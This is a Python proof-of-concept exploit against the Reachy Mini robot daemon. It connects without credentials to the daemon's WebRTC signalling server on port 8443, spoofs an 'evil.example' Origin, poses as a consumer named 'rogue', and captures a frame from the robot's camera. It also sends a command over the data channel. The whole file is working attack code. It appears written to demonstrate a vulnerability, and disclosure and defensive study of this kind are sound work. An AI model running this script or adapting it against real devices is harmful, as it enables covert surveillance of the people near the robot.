#!/usr/bin/env python3
"""Unauthenticated WebRTC camera/microphone access against Reachy Mini.

Connects to the GStreamer signalling server that the Reachy Mini daemon exposes
on TCP port 8443, registers as a consumer without any credential, starts a
session with the "reachymini" producer, answers the SDP offer with aiortc and
stores the first decoded video frame.  If the daemon opens its reliable data
channel, the script also sends a read-only command and prints the reply.

Usage:
    python3 poc.py ws://<robot>:8443 [output.jpg]
    python3 poc.py ws://<robot-ip>:8443 frame.jpg

Dependencies:
    pip install aiortc websockets pillow

The script only reads media and the daemon version.  It does not change any
configuration, move the robot, or leave persistent state on the device.
"""

import asyncio
import json
import sys
import time

import websockets
from aiortc import RTCPeerConnection, RTCSessionDescription

ORIGIN = "http://evil.example"       # the server accepts any Origin
PRODUCER_NAME = "reachymini"


async def receive_frame(pc, output, state):
    @pc.on("track")
    async def on_track(track):
        if track.kind != "video":
            return
        end = time.time() + 120
        while time.time() < end:
            try:
                frame = await asyncio.wait_for(track.recv(), 10)
            except Exception:
                continue
            frame.to_image().save(output)
            state["frame"] = True
            print("FRAME: %dx%d %s" % (frame.width, frame.height,
                                        frame.format.name))
            print("saved", output)
            return


async def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 1

    url = sys.argv[1]
    output = sys.argv[2] if len(sys.argv) > 2 else "frame.jpg"

    state = {"frame": False}
    pc = RTCPeerConnection()
    await receive_frame(pc, output, state)

    @pc.on("datachannel")
    def on_datachannel(channel):
        print("DATACHANNEL:", channel.label)

        @channel.on("open")
        def on_open():
            # Read-only command: proves control frames are accepted.
            channel.send(json.dumps({"type": "get_version"}))

        @channel.on("message")
        def on_message(message):
            print("DATA REPLY:", message)

    async with websockets.connect(url, origin=ORIGIN, max_size=None) as ws:
        welcome = json.loads(await asyncio.wait_for(ws.recv(), 20))
        print("WELCOME:", json.dumps(welcome))

        await ws.send(json.dumps({
            "type": "setPeerStatus",
            "roles": ["consumer"],
            "meta": {"name": "rogue"},
        }))
        await asyncio.sleep(0.5)
        await ws.send(json.dumps({"type": "list"}))

        producer = None
        deadline = time.time() + 30
        while time.time() < deadline and producer is None:
            msg = json.loads(await asyncio.wait_for(ws.recv(), 15))
            print("MSG:", msg.get("type"))
            if msg.get("type") == "list":
                for p in msg.get("producers", []):
                    meta = p.get("meta") or {}
                    if meta.get("name") == PRODUCER_NAME:
                        producer = p["id"]
                        break
                if producer is None and msg.get("producers"):
                    producer = msg["producers"][0]["id"]
        if producer is None:
            print("no producer announced")
            return 1
        print("PRODUCER:", producer)

        await ws.send(json.dumps({"type": "startSession", "peerId": producer}))

        session_id = None
        offer = None
        while offer is None:
            msg = json.loads(await asyncio.wait_for(ws.recv(), 30))
            print("MSG:", msg.get("type"), (msg.get("sdp") or {}).get("type"))
            if msg.get("type") == "sessionStarted":
                session_id = msg.get("sessionId")
            if msg.get("type") == "peer" and isinstance(msg.get("sdp"), dict):
                if msg["sdp"].get("type") == "offer":
                    session_id = msg.get("sessionId", session_id)
                    offer = msg["sdp"]["sdp"]

        await pc.setRemoteDescription(RTCSessionDescription(sdp=offer, type="offer"))
        for transceiver in pc.getTransceivers():
            transceiver.direction = "recvonly"
        answer = await pc.createAnswer()
        await pc.setLocalDescription(answer)
        await ws.send(json.dumps({
            "type": "peer",
            "sessionId": session_id,
            "sdp": {"type": "answer", "sdp": pc.localDescription.sdp},
        }))
        print("ANSWER SENT")

        local_candidates = []

        @pc.on("icecandidate")
        def on_ice(candidate):
            if candidate is not None:
                local_candidates.append(candidate)

        async def send_candidates():
            sent = 0
            while not state["frame"]:
                while sent < len(local_candidates):
                    cand = local_candidates[sent]
                    sent += 1
                    await ws.send(json.dumps({
                        "type": "peer",
                        "sessionId": session_id,
                        "ice": {"candidate": cand.candidate,
                                "sdpMLineIndex": cand.sdpMLineIndex},
                    }))
                await asyncio.sleep(0.2)

        pump = asyncio.create_task(send_candidates())

        end = time.time() + 120
        while time.time() < end and not state["frame"]:
            try:
                msg = json.loads(await asyncio.wait_for(ws.recv(), 5))
            except asyncio.TimeoutError:
                continue
            if msg.get("type") == "peer" and isinstance(msg.get("ice"), dict):
                from aiortc.sdp import candidate_from_sdp
                raw = msg["ice"].get("candidate") or ""
                if not raw.startswith("candidate:"):
                    continue
                candidate = candidate_from_sdp(raw.split(":", 1)[1])
                candidate.sdpMLineIndex = msg["ice"].get("sdpMLineIndex", 0)
                candidate.sdpMid = msg["ice"].get("sdpMid", "0")
                await pc.addIceCandidate(candidate)

        pump.cancel()
        await asyncio.sleep(2)   # allow a data-channel reply to arrive
        print("connection:", pc.connectionState, "frame:", state["frame"])

    await pc.close()
    return 0 if state["frame"] else 2


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
